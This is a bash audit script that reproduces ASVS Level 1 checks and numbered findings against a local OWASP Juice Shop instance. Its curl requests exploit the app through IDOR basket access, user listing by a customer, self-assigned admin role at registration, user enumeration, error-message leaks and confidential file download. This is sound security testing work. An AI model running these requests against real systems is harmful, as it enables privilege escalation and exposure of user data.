#!/usr/bin/env bash
# WS6 — reproduce the ASVS Level 1 checks and the confirmed findings against a LOCAL Juice Shop.
# Usage:  ./verify-asvs.sh [base_url]     (default http://localhost:3000)
# Safe to run repeatedly; it only creates throwaway accounts on your own local instance.
set -euo pipefail
BASE="${1:-http://localhost:3000}"
pass() { printf '  \033[32mPASS\033[0m %s\n' "$1"; }
fail() { printf '  \033[31mFAIL\033[0m %s\n' "$1"; }
code() { curl -s -o /dev/null -w '%{http_code}' "$@"; }
reg()  { curl -s -o /dev/null -X POST -H 'Content-Type: application/json' \
          -d "{\"email\":\"$1\",\"password\":\"$2\",\"passwordRepeat\":\"$2\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"x\"}" \
          "$BASE/api/Users"; }
login() { curl -s -X POST -H 'Content-Type: application/json' \
          -d "{\"email\":\"$1\",\"password\":\"$2\"}" "$BASE/rest/user/login"; }

echo "Target: $BASE"
curl -sf "$BASE/rest/admin/application-version" >/dev/null || { echo "Juice Shop is not up at $BASE"; exit 1; }
R=$RANDOM

echo
echo "V2.1.1 Password length >= 12"
c=$(code -X POST -H 'Content-Type: application/json' \
   -d "{\"email\":\"pw$R@urg.test\",\"password\":\"1\",\"passwordRepeat\":\"1\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"x\"}" \
   "$BASE/api/Users")
[ "$c" = "201" ] && fail "1-char password accepted (HTTP $c) — F-07" || pass "short password rejected (HTTP $c)"

echo
echo "V4.2.1 No IDOR between users"
EA="a$R@urg.test"; EB="b$R@urg.test"
reg "$EA" "Passw0rd!x"; reg "$EB" "Passw0rd!x"
read -r TA BIDA < <(login "$EA" "Passw0rd!x" | python3 -c "import json,sys;a=json.load(sys.stdin)['authentication'];print(a['token'],a['bid'])")
BIDB=$(login "$EB" "Passw0rd!x" | python3 -c "import json,sys;print(json.load(sys.stdin)['authentication']['bid'])")
own=$(code -H "Authorization: Bearer $TA" "$BASE/rest/basket/$BIDA")
other=$(code -H "Authorization: Bearer $TA" "$BASE/rest/basket/$BIDB")
echo "  A->A basket HTTP $own ; A->B basket HTTP $other"
[ "$other" = "200" ] && fail "A can read B's basket — F-06" || pass "cross-user basket blocked"

echo
echo "V4.1.3 Function-level access control"
uc=$(code -H "Authorization: Bearer $TA" "$BASE/api/Users")
n=$(curl -s -H "Authorization: Bearer $TA" "$BASE/api/Users" | python3 -c "import json,sys;print(len(json.load(sys.stdin).get('data',[])))" 2>/dev/null || echo 0)
echo "  customer GET /api/Users HTTP $uc, users returned: $n"
[ "$uc" = "200" ] && fail "customer can list all users — F-05" || pass "admin endpoint not reachable by customer"

echo
echo "V7.4.1 Generic error handling"
body=$(curl -s -X POST -H 'Content-Type: application/json' -d '{}' "$BASE/rest/user/reset-password")
echo "$body" | grep -q "/juice-shop/" && fail "stack trace / server paths leaked — F-03" || pass "no stack trace in error"
echo "$body" | grep -qE "17[0-9]\.|192\.168\." && fail "internal IP leaked — F-04" || pass "no internal IP in error"

echo
echo "V14.4.3 Content-Security-Policy header"
hdr=$(curl -s -D - -o /dev/null "$BASE/" | grep -i "content-security-policy" || true)
[ -z "$hdr" ] && fail "no CSP header — F-09" || pass "CSP present: $hdr"

echo
echo "Extra confirmed findings"
# F-01 client-controlled admin role
ar=$(curl -s -X POST -H 'Content-Type: application/json' \
   -d "{\"email\":\"adm$R@urg.test\",\"password\":\"Passw0rd!x\",\"passwordRepeat\":\"Passw0rd!x\",\"role\":\"admin\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"x\"}" \
   "$BASE/api/Users" | python3 -c "import json,sys;print(json.load(sys.stdin).get('data',{}).get('role'))" 2>/dev/null || echo "?")
echo "  registered role returned by API: $ar"
[ "$ar" = "admin" ] && fail "client set role=admin — F-01" || pass "role not client-controlled"
# F-02 user enumeration
known=$(curl -s "$BASE/rest/user/security-question?email=admin@juice-sh.op")
unknown=$(curl -s "$BASE/rest/user/security-question?email=nope$R@nope.test")
echo "  known email -> ${known:0:40}"
echo "  unknown email -> ${unknown:0:40}"
# F-08 sensitive files in /ftp
ftp=$(code "$BASE/ftp/acquisitions.md")
echo "  GET /ftp/acquisitions.md HTTP $ftp"
[ "$ftp" = "200" ] && fail "confidential file downloadable — F-08" || pass "/ftp file not served"
echo
echo "Done."
